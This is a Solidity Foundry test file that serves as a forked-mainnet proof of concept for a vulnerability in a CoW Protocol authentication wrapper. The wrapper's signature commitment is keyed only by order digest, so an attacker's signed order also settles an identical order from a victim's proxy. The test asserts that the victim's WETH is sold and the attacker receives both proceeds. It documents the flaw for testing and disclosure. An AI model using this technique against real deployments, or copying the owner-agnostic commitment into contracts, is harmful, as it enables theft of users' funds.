// SPDX-License-Identifier: MIT OR Apache-2.0
// solhint-disable one-contract-per-file
pragma solidity ^0.8;

import {Test} from "forge-std/Test.sol";
import {IERC1271} from "openzeppelin-contracts/contracts/interfaces/IERC1271.sol";
import {IERC20} from "openzeppelin-contracts/contracts/interfaces/IERC20.sol";
import {CowAuthLibrary} from "src/CowAuthWrapper.sol";
import {ICowSettlement} from "src/CowWrapper.sol";
import {
    BasicAuthWrapper,
    WRAPPER_AND_APP_DATA_TYPE_HASH,
    WRAPPER_PARAMS_TYPE_HASH,
    WrapperParams
} from "src/examples/BasicAuthWrapper.sol";

// ---------------------------------------------------------------------------
// Test helpers
// ---------------------------------------------------------------------------

/// @dev The solver-management functions of CoW Protocol's mainnet authenticator.
interface ICowAllowListAuthentication {
    function manager() external view returns (address);
    function addSolver(address solver) external;
}

/// @dev A per-user smart account that holds the user's funds and delegates order validation to the wrapper,
///      as in "funding option 2" of `docs/CowAuthWrapper.md`.
contract ForwardingProxy is IERC1271 {
    // solhint-disable-next-line immutable-vars-naming
    IERC1271 public immutable wrapper;

    constructor(IERC1271 wrapper_) {
        wrapper = wrapper_;
    }

    function isValidSignature(bytes32 digest, bytes calldata signature) external view returns (bytes4) {
        return wrapper.isValidSignature(digest, signature);
    }
}

/// @dev `BasicAuthWrapper` where each user's orders are owned by their `ForwardingProxy`.
contract ProxyOwnedAuthWrapper is BasicAuthWrapper {
    mapping(address user => address proxy) public proxyOf;

    constructor(ICowSettlement settlement) BasicAuthWrapper(settlement) {}

    function setProxy(address user, address proxy) external {
        proxyOf[user] = proxy;
    }

    function _settlementOrderOwner(bytes calldata, bytes calldata wrapperParams)
        internal
        view
        override
        returns (address)
    {
        return proxyOf[abi.decode(wrapperParams, (WrapperParams)).target];
    }
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

/// @notice Forked mainnet test demonstrating that the commitment `_wrap` stores for `isValidSignature` is keyed
///         by the settlement order digest only. The digest doesn't include the order owner, so while one user's
///         order is committed, the real GPv2 settlement also fills an identical order from any other account
///         that delegates `isValidSignature` to the same wrapper, although that account's user never signed it.
/// @dev Requires the `MAINNET_RPC_URL` environment variable (a mainnet RPC URL), and is skipped without it.
contract CowAuthWrapperDigestCollisionTest is Test {
    ICowSettlement internal constant SETTLEMENT = ICowSettlement(0x9008D19f58AAbD9eD0D60971565AA8510560ab41);
    IERC20 internal constant WETH = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IERC20 internal constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    uint256 internal constant FORK_BLOCK = 21_000_000;

    bytes32 internal constant KIND_SELL = keccak256("sell");
    bytes32 internal constant BALANCE_ERC20 = keccak256("erc20");
    // GPv2 trade flags: sell order, fill-or-kill, ERC-20 balances, EIP-1271 signing scheme (`0b10 << 5`).
    uint256 internal constant EIP1271_SELL_ORDER_FLAGS = 2 << 5;

    uint256 internal constant SELL_AMOUNT = 1 ether;
    uint256 internal constant BUY_AMOUNT = 2000e6;

    ProxyOwnedAuthWrapper internal wrapper;

    // An account controlled by the adversary, a solver: it signs an ordinary order through the wrapper, used as
    // `WrapperParams.target`, and receives the proceeds.
    uint256 internal attackerKey;
    address internal attacker;
    ForwardingProxy internal attackerProxy;

    // An honest user of the same wrapper, who never signs anything.
    address internal victim;
    ForwardingProxy internal victimProxy;

    function setUp() public {
        string memory rpcUrl = vm.envOr("MAINNET_RPC_URL", string(""));
        if (bytes(rpcUrl).length == 0) {
            vm.skip(true);
            return;
        }
        vm.createSelectFork(rpcUrl, FORK_BLOCK);

        attackerKey = uint256(keccak256("attacker"));
        attacker = vm.addr(attackerKey);
        victim = makeAddr("victim");

        wrapper = new ProxyOwnedAuthWrapper(SETTLEMENT);

        // Register the wrapper as a solver so it can call settle, and the test contract so it can call
        // wrappedSettle.
        ICowAllowListAuthentication auth = ICowAllowListAuthentication(address(SETTLEMENT.authenticator()));
        vm.startPrank(auth.manager());
        auth.addSolver(address(wrapper));
        auth.addSolver(address(this));
        vm.stopPrank();

        // Each user holds WETH in their own proxy, approved for trading as CoW Protocol requires.
        attackerProxy = _deployFundedProxy(attacker);
        victimProxy = _deployFundedProxy(victim);

        // Liquidity for the settlement to pay out the bought USDC.
        deal(address(USDC), address(SETTLEMENT), USDC.balanceOf(address(SETTLEMENT)) + 2 * BUY_AMOUNT);
    }

    // -----------------------------------------------------------------------
    // Settlement order digest collision
    // -----------------------------------------------------------------------

    function test_wrappedSettle_fillsOtherProxyWithSameOrderDigest() public {
        // The attacker signs an order through the wrapper: sell WETH from their proxy for USDC sent to them.
        WrapperParams memory params = WrapperParams({target: attacker, amount: 42_000e18, label: "my-wrapper-label"});
        bytes32 nestedAppData = keccak256("collision-app-data");
        (, bytes32 orderAppData) = _appDataHashes(nestedAppData, params);

        uint32 validTo = uint32(block.timestamp + 1 hours);
        bytes memory orderData =
            _buildEncodeData(address(WETH), address(USDC), attacker, SELL_AMOUNT, BUY_AMOUNT, validTo, orderAppData, 0);

        bytes memory wrapperData;
        {
            bytes32 wrapperOrderDigest = _orderDigest(
                wrapper.WRAPPER_DOMAIN_SEPARATOR(), wrapper.ORDER_PLUS_WRAPPER_AND_APP_DATA_TYPE_HASH(), orderData
            );
            (uint8 v, bytes32 r, bytes32 s) = vm.sign(attackerKey, wrapperOrderDigest);
            wrapperData = _buildWrapperData(nestedAppData, orderData, abi.encodePacked(r, s, v), params);
        }

        // The solver settles the attacker's order together with a copy of it owned by the victim's proxy. Both
        // trades have the same order data, so the settlement computes the same order digest for them.
        ICowSettlement.Trade[] memory trades = new ICowSettlement.Trade[](2);
        trades[0] = _buildTrade(address(attackerProxy), attacker, validTo, orderAppData);
        trades[1] = _buildTrade(address(victimProxy), attacker, validTo, orderAppData);

        uint256 attackerUsdcBefore = USDC.balanceOf(attacker);
        wrapper.wrappedSettle(_settleData(trades), _chained(wrapperData));

        // The victim's WETH was sold on the terms of the attacker's order, and the attacker received both proceeds.
        bytes32 settlementOrderDigest =
            _orderDigest(wrapper.SETTLEMENT_DOMAIN_SEPARATOR(), CowAuthLibrary.ORDER_TYPE_HASH, orderData);
        assertGt(SETTLEMENT.filledAmount(abi.encodePacked(settlementOrderDigest, address(victimProxy), validTo)), 0);
        assertEq(WETH.balanceOf(address(victimProxy)), 0, "victim's WETH was sold");
        assertEq(USDC.balanceOf(attacker) - attackerUsdcBefore, 2 * BUY_AMOUNT, "attacker got both proceeds");
    }

    // -----------------------------------------------------------------------
    // Helpers
    // -----------------------------------------------------------------------

    function _deployFundedProxy(address user) internal returns (ForwardingProxy proxy) {
        proxy = new ForwardingProxy(IERC1271(address(wrapper)));
        wrapper.setProxy(user, address(proxy));
        deal(address(WETH), address(proxy), SELL_AMOUNT);
        // Read the relayer first: `vm.prank` would otherwise apply to the `vaultRelayer()` call.
        address vaultRelayer = SETTLEMENT.vaultRelayer();
        vm.prank(address(proxy));
        WETH.approve(vaultRelayer, type(uint256).max);
    }

    /// @notice A GPv2 trade for the order built by `_buildEncodeData`, owned by the EIP-1271 account `orderOwner`.
    function _buildTrade(address orderOwner, address receiver, uint32 validTo, bytes32 orderAppData)
        internal
        pure
        returns (ICowSettlement.Trade memory)
    {
        return ICowSettlement.Trade({
            sellTokenIndex: 0,
            buyTokenIndex: 1,
            receiver: receiver,
            sellAmount: SELL_AMOUNT,
            buyAmount: BUY_AMOUNT,
            validTo: validTo,
            appData: orderAppData,
            feeAmount: 0,
            flags: EIP1271_SELL_ORDER_FLAGS,
            executedAmount: 0,
            // An EIP-1271 signature is the owner followed by the data passed to `isValidSignature`.
            signature: abi.encodePacked(orderOwner)
        });
    }

    /// @notice Settles `trades` of WETH for USDC at 1 WETH = 2000 USDC, exactly the orders' limit price.
    function _settleData(ICowSettlement.Trade[] memory trades) internal pure returns (bytes memory) {
        address[] memory tokens = new address[](2);
        tokens[0] = address(WETH);
        tokens[1] = address(USDC);
        uint256[] memory clearingPrices = new uint256[](2);
        clearingPrices[0] = BUY_AMOUNT;
        clearingPrices[1] = SELL_AMOUNT;
        return abi.encodeCall(ICowSettlement.settle, (tokens, clearingPrices, trades, _emptyInteractions()));
    }

    // The helpers below are the same as in `CowAuthWrapperTest`.

    function _chained(bytes memory wrapperData) internal pure returns (bytes memory) {
        return abi.encodePacked(uint16(wrapperData.length), wrapperData);
    }

    function _appDataHashes(bytes32 nestedAppData, WrapperParams memory params)
        internal
        pure
        returns (bytes32 wrapperParamsHash, bytes32 orderAppData)
    {
        wrapperParamsHash = keccak256(
            abi.encode(WRAPPER_PARAMS_TYPE_HASH, params.target, params.amount, keccak256(bytes(params.label)))
        );
        orderAppData = keccak256(abi.encodePacked(WRAPPER_AND_APP_DATA_TYPE_HASH, nestedAppData, wrapperParamsHash));
    }

    function _buildWrapperData(
        bytes32 nestedAppData,
        bytes memory orderData,
        bytes memory signature,
        WrapperParams memory params
    ) internal pure returns (bytes memory wrapperData) {
        wrapperData = abi.encodePacked(nestedAppData, orderData, signature, abi.encode(params));
    }

    function _buildEncodeData(
        address sellToken,
        address buyToken,
        address receiver,
        uint256 sellAmount,
        uint256 buyAmount,
        uint32 validTo,
        bytes32 orderAppData,
        uint256 feeAmount
    ) internal pure returns (bytes memory) {
        return abi.encode(
            sellToken,
            buyToken,
            receiver,
            sellAmount,
            buyAmount,
            validTo,
            orderAppData,
            feeAmount,
            KIND_SELL,
            false,
            BALANCE_ERC20,
            BALANCE_ERC20
        );
    }

    function _orderDigest(bytes32 domainSeparator, bytes32 typeHash, bytes memory orderData)
        internal
        pure
        returns (bytes32)
    {
        bytes32 structHash = keccak256(abi.encodePacked(typeHash, orderData));
        return keccak256(abi.encodePacked("\x19\x01", domainSeparator, structHash));
    }

    function _emptyInteractions() internal pure returns (ICowSettlement.Interaction[][3] memory) {} // solhint-disable-line no-empty-blocks
}
